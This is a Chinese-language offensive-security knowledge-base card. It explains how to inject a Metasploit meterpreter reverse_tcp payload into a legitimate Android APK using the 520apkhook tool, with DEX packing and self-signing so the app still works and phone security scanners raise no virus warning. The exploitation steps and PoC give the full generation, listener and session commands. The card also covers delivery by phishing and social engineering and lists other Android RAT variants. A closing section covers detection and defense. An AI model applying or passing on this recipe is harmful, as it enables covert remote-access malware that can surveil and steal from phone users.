---
id: mobile-android-apk-inject-msf-payload-host-app-hardening-bypass
title: 木马化正常 APK：520apkhook 注入 MSF meterpreter payload + DEX 加固重打包，宿主应用可正常使用并规避手机管家安装查杀
type: scenario
domain: mobile
path: mobile/android
technique: apk-payload-injection-host-app-repackage
tags:
- android
- apk
- payload-injection
- trojan
- metasploit
- meterpreter
- repackage
- dex-shell
- av-evasion
- mobile
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V908
  verified_at: '2026-11-17T15:27:46+08:00'
  notes: 已对照原文与全部4张图核对：图01 宿主『虚拟电话』正常界面运行并申请读取联系人（宿主可用），图02 华为安装页仅『该应用安装来源未告知...是否符合《华为终端质量检测和安全审查标准》』来源提示、图03 VIVO『外部来源应用，未经vivo安全性和兼容性检测』、图04 小米普通安装页（无风险告警），与卡内如实描述一致；hook.py --lhost/--lport/-n、随机字符串改写 payload、payload 三选项、单 classes.dex 限制、DEX 加固替换、证书自签名、Final_Infected.apk+handler.rc、msfconsole -r handler.rc、Android 11 meterpreter 会话（u0_a53、com.zhangy.vphone、armv81）均与原文一致。注意：原文未提供注入/加固实现细节，也未给出安全管家引擎无检出数据（仅安装页截图），confidence medium 恰当；卡内 apksheller 一代壳机制为引用项目的背景说明。dedup：与 source-level-av-evasion-meterpreter-loader（独立 payload APK 源码级免杀）为 related 不同场景，与 first-gen-dex-packer、debuggable-repack 等壳/重打包卡不同 sink，dedup_review 成立，force 新增合理。原文无受影响版本，未设 versions；PoC 未执行。
url: /docs/mobile/android/mobile-android-apk-inject-msf-payload-host-app-hardening-bypass/
draft: false
kb_aliases:
- 520apkhook
- APK 注入 payload
- 正常 APK 木马化
- msf payload 注入正常应用
- APK 二次打包远控
- APK Infector
- apksheller DEX 加固
---

## 一句话结论

把 msfvenom 生成的 Android meterpreter payload 注入一个正常的 APK（520apkhook 工具，基于 APK Infector + Java 层 DEX 加固脚本），重新签名后得到的安装包在外观、包名和功能上都保持宿主应用原样（可正常打开使用），payload 在后台建立 meterpreter 会话；由于包结构与清单不再是原始 msf 样本，手机自带安全管家在安装时不出现“病毒/风险应用”告警（仍可能出现厂商的“未知来源”提示），从而实现更隐蔽的旁加载投递。

## 原理

- **原始 msf APK 的两个明显特征**：直接用 `msfvenom -p android/meterpreter/reverse_tcp` 生成的 APK 是一个没有界面的独立程序（桌面只有一个图标，点开无界面），且包名固定（`com.metasploit.stage`）、Manifest 带 metasploit scheme 的 intent-filter、内置固定 stage loader 代码——安装时手机管家/应用市场按这些静态特征即可告警或直接查杀。
- **木马化思路（宿主 + 载荷共存）**：选定一个用户愿意安装的正常 APK 作为“宿主”，把 meterpreter payload 合入其代码/壳中，使：
  1. 应用包名、图标、签名后的安装体验与宿主一致，用户打开的是宿主真实界面，正常工作；
  2. payload 在后台服务/加载器中运行并回连 MSF handler；
  3. 安装包不再呈现 msf 样本的包名/清单/loader 特征，静态查杀命中率下降。
- **DEX 加固/壳的作用**：520apkhook 使用 Java 层“一键加固”脚本（apksheller 思路，属第一代 DEX 壳）处理 dex：原始（含注入后）classes.dex 被加密隐藏、由壳 Application 在 `attachBaseContext` 阶段解密并交给 `DexClassLoader` 加载。这一层既保护宿主/载荷 dex 的静态特征，也让安装包看起来像一个加壳的正常应用。
- **为什么能绕安装检测**：厂商安全管家在“安装”环节主要做静态扫描与黑名单比对（已知恶意包名、签名、样本 hash、典型清单/代码特征）。木马化后的 APK 是合法应用的二次打包（自签名），不含原始 msf 样本特征，因此不触发“病毒”类告警；但厂商的“外部来源应用未经安全检测”等通用提示仍会展示（原文截图中华为、VIVO 均出现来源提示，小米为普通安装页），需要结合社工话术诱导用户继续安装。
- **回连与远控**：payload 使用 `android/meterpreter/reverse_tcp`（或 http/https），安装后主动连接攻击者监听端口，获得 meterpreter 会话后可执行 `sysinfo`、`app_list`、文件浏览、录音拍照等后渗透操作（原文会话显示 Android 11）。
- **限制**：该工具当前只支持单 `classes.dex` 的宿主（多 dex 应用需先合并/处理），签名需自备证书；目标是否拦截取决于厂商检测策略与安装来源限制，Android 高版本的“未知来源/安装未知应用”权限也需用户开启。

## 触发条件

- 攻击者具备 Linux/macOS 环境，安装 python3、JDK 8 与 metasploit-framework，能运行 520apkhook 与 msfconsole。
- 选择一个目标用户可能安装的正常 APK 作为宿主（单 dex），并具备其二次打包与自签名能力。
- 受害者允许“安装未知来源应用”，并通过钓鱼链接/网盘/IM 等方式安装该 APK；安装时用户忽略厂商的未知来源提示继续安装。
- 受害设备可出网访问攻击者的 LHOST:LPORT（同网段、公网 VPS 或反连隧道）。

## 利用步骤

1. 准备宿主 APK（如常见工具类应用）与 520apkhook 工具。
2. 生成木马 APK：`python3 hook.py --lhost <攻击IP> --lport <端口> -n ./base.apk`，按提示选择 payload 类型（如 `android/meterpreter/reverse_tcp`）。工具会随机化字符串改写 msf payload、注入宿主、执行 DEX 加固并输出 `Final_Infected.apk` 与 `handler.rc`。
3. 按提示输入证书信息完成自签名（CN/OU/O/L/ST/C），得到可安装的最终 APK。
4. 启动监听：`msfconsole -r handler.rc`（handler 中为 `exploit/multi/handler` + `android/meterpreter/reverse_tcp`，LHOST/LPORT 与生成时一致，`exitonsession false`）。
5. 投递 `Final_Infected.apk`，诱导受害者开启未知来源并安装；宿主应用可正常打开，降低受害者怀疑。
6. 受害设备回连后 `sessions -i <id>` 进入 meterpreter，执行 `sysinfo`、`ls`、`app_list` 等后渗透命令（原文在 Android 11 设备上取得会话）。

## PoC

```text
# 生成注入后的 APK（选择 android/meterpreter/reverse_tcp）
python3 hook.py --lhost 192.168.0.21 --lport 1433 -n ./base.apk
# 输出：Final_Infected.apk + handler.rc

# 启动监听
msfconsole -r handler.rc
# use exploit/multi/handler; set payload android/meterpreter/reverse_tcp; exploit -j

# 受害设备安装后回连
msf6 > sessions
#  1  meterpreter dalvik/android  u0_a53 @ localhost  192.168.0.21:1433 -> ...
msf6 > sessions 1
meterpreter > sysinfo   # Android 11 - Linux 5.4.61 (armv81)
```

说明：原文为工具使用说明，未提供注入/加固的实现细节与回连抓包；截图中华为/VIVO 安装页仍显示“外部来源应用”提示，但无病毒类告警（小米为普通安装页）。本会话未执行。

## 变体与关联

- **纯 payload APK 的免杀改进**：不注入宿主，而是把 msf stage 源码移植到自建工程并做源码级改写以降低 VT 检出（见关联卡）。
- **DEX 壳机制**：第一代 DEX 加固（assets 中加密 dex + StubApplication/DexClassLoader）既是本例的“加固”手段，也是逆向侧的脱壳对象（见关联卡）。
- **其它 RAT**：Ahmyth、DroidJack/SandroRAT、Anubis 等 Android RAT 的投放同样常采用“正常应用外壳 + 后台服务”的思路；也可用 VirtualApp 容器加载未安装的 payload 插件。
- **投递变体**：钓鱼网页伪装应用市场、二维码下载、IM 直发 APK、伪装系统更新等。
- 关联：[[mobile-android-apk-source-level-av-evasion-meterpreter-loader]]、[[mobile-android-first-gen-dex-packer-attachbasecontext-classloader]]、[[mobile-android-apk-debuggable-repack-jadx-attach]]、[[mobile-android-ahmyth-rat-static-command-map]]。

## 检测与防御

- **检测**：
  - 应用签名与官方渠道不一致（二次打包自签名）、包名相同但签名指纹不同；
  - 加壳特征（assets 内加密 dex/未知 blob、壳 Application、`DexClassLoader` 动态加载、`attachBaseContext` 中解密逻辑）；
  - 应用进程存在非预期后台连接/长连接、非宿主功能的敏感权限（录屏、无障碍、短信、设备管理）；
  - 安装来源为浏览器/IM/文件管理器且被标记“未知来源”。
- **防御**：强制 Play Protect/厂商安全检测与官方商店安装；MDM 禁止未知来源与旁加载；校验应用签名（App 自身做签名校验/完整性校验）；对 APK 做动态沙箱行为分析（回连、动态加载 dex）；用户侧不安装来源不明的 APK，安装页出现“外部来源”提示时核实开发者与签名。
